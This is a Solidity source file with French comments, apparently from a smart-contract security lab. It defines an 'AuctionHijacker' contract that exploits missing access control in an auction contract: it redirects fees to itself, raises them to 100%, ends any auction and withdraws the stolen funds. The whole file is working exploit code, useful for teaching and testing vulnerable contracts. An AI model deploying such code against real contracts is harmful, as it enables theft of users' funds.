// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

// Interface des fonctions de AdminAuction dont l'attaquant a besoin.
// Nom different de IAdminAuction (deja utilise par ReentrancyAttacker) pour eviter un conflit.
interface IAuctionAdmin {
    function bid(uint256 id) external payable;
    function endAuction(uint256 id) external;
    function setFee(uint256 newFeeBps) external;
    function setFeeRecipient(address newRecipient) external;
    function withdraw() external;
    function pendingReturns(address account) external view returns (uint256);
}

/// @notice Contrat de laboratoire exploitant l'absence de controle d'acces.
contract AuctionHijacker {
    IAuctionAdmin public immutable target;
    address public immutable owner;

    constructor(IAuctionAdmin _target) {
        target = _target;
        owner = msg.sender;
    }

    // Detourne les frais : se designe destinataire et les monte a 100 %.
    function stealFees() external {
        require(msg.sender == owner, "Reserve au proprietaire");
        target.setFeeRecipient(address(this));
        target.setFee(10_000); // 100 %
    }

    // Cloture n'importe quelle enchere (aucune restriction cote contrat).
    function endAuctionNow(uint256 id) external {
        require(msg.sender == owner, "Reserve au proprietaire");
        target.endAuction(id);
    }

    // Recupere les frais voles credites a ce contrat.
    function withdraw() external {
        require(msg.sender == owner, "Reserve au proprietaire");
        target.withdraw();
    }

    receive() external payable {}
}
